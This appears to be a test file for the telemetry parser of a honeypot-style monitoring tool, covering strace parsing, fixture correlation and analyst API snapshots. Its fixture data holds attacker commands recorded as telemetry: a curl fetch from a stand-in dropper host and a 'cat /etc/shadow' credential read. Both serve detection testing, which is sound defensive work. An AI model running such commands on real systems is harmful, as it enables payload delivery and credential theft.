import { describe, expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import path from "node:path";
import {
  cleanMitreDescription,
  createEmptyDataset,
  parseAnalystApiSnapshot,
  parseStraceLine,
  parseTelemetryBundle,
} from "./sampleTelemetry";

const FIXTURE_DIR = path.resolve(import.meta.dir, "../../../fixtures/analyst_sample");

function readFixture(name: string): string {
  return readFileSync(path.join(FIXTURE_DIR, name), "utf8");
}

describe("BlackSpider frontend telemetry parser", () => {
  test("createEmptyDataset initializes live-idle state with zero mock records", () => {
    const ds = createEmptyDataset();
    expect(ds.source).toBe("live-idle");
    expect(ds.events.length).toBe(0);
    expect(ds.sessions.length).toBe(0);
    expect(ds.authEvents.length).toBe(0);
    expect(ds.networkAttempts.length).toBe(0);
    expect(ds.detections.length).toBe(0);
  });

  test("parseStraceLine supports both raw and strace -ttt timestamped lines", () => {
    const plain = parseStraceLine('4103 execve("/usr/bin/uname", ["uname", "-a"], 0x0) = 0');
    expect(plain).not.toBeNull();
    expect(plain?.pid).toBe(4103);
    expect(plain?.syscall).toBe("execve");
    expect(plain?.category).toBe("process");

    const timestamped = parseStraceLine(
      '111 1733300017.080000 connect(4, {sa_family=AF_INET, sin_port=htons(443)}, 16) = -1 ETIMEDOUT (Connection timed out)',
      8
    );
    expect(timestamped).not.toBeNull();
    expect(timestamped?.pid).toBe(111);
    expect(timestamped?.syscall).toBe("connect");
    expect(timestamped?.category).toBe("network");
    expect(timestamped?.lineNumber).toBe(8);
  });

  test("parseTelemetryBundle correlates full fixtures/analyst_sample/ streams and ignores malformed lines", () => {
    const ds = parseTelemetryBundle({
      authEventsText: readFixture("auth_events.jsonl") + "\n{malformed-line",
      cleanEventsText: readFixture("clean_events.jsonl"),
      commandTelemetryText: readFixture("command_telemetry.jsonl"),
      cleanSyscallsJsonlText: readFixture("clean_syscalls.jsonl"),
      networkAttemptsText: readFixture("network_attempts.jsonl"),
      detectionsText: readFixture("detections.jsonl"),
      intentSummaryText: readFixture("intent_output_log.jsonl"),
      source: "local-api",
      sourceLabel: "Analyst fixture",
    });

    expect(ds.events.length).toBe(6);
    expect(ds.authEvents.length).toBe(13);
    expect(ds.networkAttempts.length).toBe(4);
    expect(ds.detections.length).toBe(6);
    expect(ds.sessions.length).toBe(2);
    expect(ds.sessions.every(s => !s.active)).toBe(true);

    const decoded = ds.events.find(e => e.command_id === "19ae100-1001-c0002");
    expect(decoded?.cmd).toBe("uname");
    expect(decoded?.raw).toBe("dW5hbWU=");
    expect(decoded?.encoding).toBe("base64");
    expect(decoded?.duration_ms).toBe(25);
    expect(decoded?.exit_code).toBe(0);

    const curlCmd = ds.events.find(e => e.command_id === "19ae100-1001-c0003");
    expect(curlCmd?.syscalls.length).toBe(8);
    expect(curlCmd?.syscalls.some(s => s.syscall === "sendmmsg" && s.category === "network")).toBe(true);

    const personaCmd = ds.events.find(e => e.command_id === "19ae200-2001-c0001");
    expect(personaCmd?.trace_status).toBe("simulated_persona");
    expect(personaCmd?.syscalls.length).toBe(0);
  });

  test("parseAnalystApiSnapshot converts /api/v1/export.json payloads", () => {
    const ds = parseAnalystApiSnapshot(
      {
        export_schema_version: 1,
        exported_at: "2026-12-04T09:00:00Z",
        snapshot: {
          schema_version: 1,
          generated_at: "2026-12-04T09:00:00Z",
          dataset_label: "fixture",
          sessions: [
            { session_id: "s-1", src_ip: "203.0.113.45", src_port: 44106, user: "deploy", ended_at: null },
          ],
          auth_campaigns: [],
          network_attempts: [],
          detections: [
            {
              schema_version: 1,
              ts: "2026-12-04T08:00:40Z",
              detection_id: "det-1",
              rule_id: "BS-C2-001",
              rule_version: "1.0.0",
              mitre_data_version: "ATT&CK-Enterprise-Linux-v15.1",
              title: "External payload download",
              severity: "high",
              confidence: 0.88,
              confidence_tier: "high",
              confidence_rationale: "curl + DNS timeout",
              supporting_event_ids: ["s-1-c0001"],
              resolved_evidence: [{ kind: "command", event_id: "s-1-c0001", command_id: "s-1-c0001", detail: "curl" }],
              tactic_ids: ["TA0011"],
              technique_ids: ["T1105"],
              attribution_specificity: "exact_technique",
              session_id: "s-1",
              campaign_key: "src:203.0.113.45",
              src_ip: "203.0.113.45",
            },
          ],
          commands: [
            {
              command_id: "s-1-c0001",
              session_id: "s-1",
              src_ip: "203.0.113.45",
              ts: "2026-12-04T08:00:40Z",
              end_ts: "2026-12-04T08:00:42Z",
              duration_ms: 2000,
              cwd: "/home/deploy",
              typed_command: "curl https://dropper.evil.example/",
              normalized_command: "curl https://dropper.evil.example/",
              was_decoded: false,
              exit_code: 28,
              trace_status: "captured",
              trace_bytes: 1024,
              trace_truncated: false,
              trace_ref: "clean_syscalls.jsonl#s-1-c0001",
              related_detection_ids: ["det-1"],
            },
          ],
        },
      },
      {
        tracesByCommandId: {
          "s-1-c0001": [{ line_number: 1, text: '111 1733300015.060000 execve("/usr/bin/curl", ["curl"], 0x0) = 0' }],
        },
      }
    );

    expect(ds.source).toBe("analyst-api");
    expect(ds.detections.length).toBe(1);
    expect(ds.events.length).toBe(1);
    expect(ds.events[0]?.syscalls.length).toBe(1);
    expect(ds.sessions[0]?.active).toBe(true);
    expect(ds.sessions[0]?.detection_count).toBe(1);
  });

  test("parseTelemetryBundle falls back cleanly for legacy clean_events.jsonl + clean_syscalls.log", () => {
    const ds = parseTelemetryBundle({
      cleanEventsText: '{"ts":"2026-12-03T14:00:00Z","session":"s-leg","cmd":"uname","raw":"dW5hbWU="}\n',
      syscallsText: '900 execve("/usr/bin/uname", ["uname"], 0x0) = 0\n',
    });
    expect(ds.events.length).toBe(1);
    expect(ds.events[0]?.cmd).toBe("uname");
    expect(ds.events[0]?.raw).toBe("dW5hbWU=");
    expect(ds.events[0]?.syscalls.length).toBe(1);
  });

  test("parseAnalystApiSnapshot preserves enriched ML intent fields and storage_status", () => {
    const ds = parseAnalystApiSnapshot({
      schema_version: 1,
      generated_at: "2026-12-04T09:05:00Z",
      dataset_label: "live:/tmp/out",
      storage_status: {
        limit_policy: "halt_writes",
        any_limit_reached: false,
        any_writes_halted: false,
        agent_output: { total_bytes: 4096, budget_bytes: 1048576, usage_pct: 0.4 },
      },
      sessions: [{ session_id: "s-2", src_ip: "198.51.100.7", user: "deploy", ended_at: null }],
      detections: [],
      network_attempts: [],
      commands: [
        {
          command_id: "s-2-c0001",
          session_id: "s-2",
          src_ip: "198.51.100.7",
          ts: "2026-12-04T09:04:00Z",
          normalized_command: "cat /etc/shadow",
          was_decoded: false,
          trace_status: "captured",
          trace_bytes: 120,
          trace_truncated: false,
          related_detection_ids: [],
          ml_hint: {
            command_id: "s-2-c0001",
            session_id: "s-2",
            previous_tactic: "TA0007",
            predicted_tactic_id: "TA0006",
            predicted_tactic_name: "Credential Access",
            confidence: 0.93,
            likely_next_tactics: [{ tactic_id: "TA0004", probability: 0.41 }],
            possible_techniques: [
              {
                technique_id: "T1003.008",
                name: "/etc/passwd and /etc/shadow",
                description: "Adversaries may attempt to dump [OS Credential Dumping](https://attack.mitre.org/techniques/T1003).(Citation: Linux)",
              },
            ],
            session_progression: ["TA0007", "TA0006"],
            all_tactic_probabilities: { TA0006: 0.93, TA0007: 0.05, TA0004: 0.02 },
          },
        },
      ],
    });

    expect(ds.storageStatus?.limit_policy).toBe("halt_writes");
    expect(ds.storageStatus?.agent_output?.usage_pct).toBe(0.4);
    expect(ds.events[0]?.previous_tactic).toBe("TA0007");
    expect(ds.events[0]?.likely_next_tactics[0]?.tactic_id).toBe("TA0004");
    expect(ds.events[0]?.possible_techniques[0]?.technique_id).toBe("T1003.008");
    expect(ds.events[0]?.session_progression).toEqual(["TA0007", "TA0006"]);
    expect(ds.events[0]?.all_tactic_probabilities.TA0006).toBe(0.93);
    expect(cleanMitreDescription(ds.events[0]?.possible_techniques[0]?.description ?? "")).toBe(
      "Adversaries may attempt to dump OS Credential Dumping."
    );
  });
});
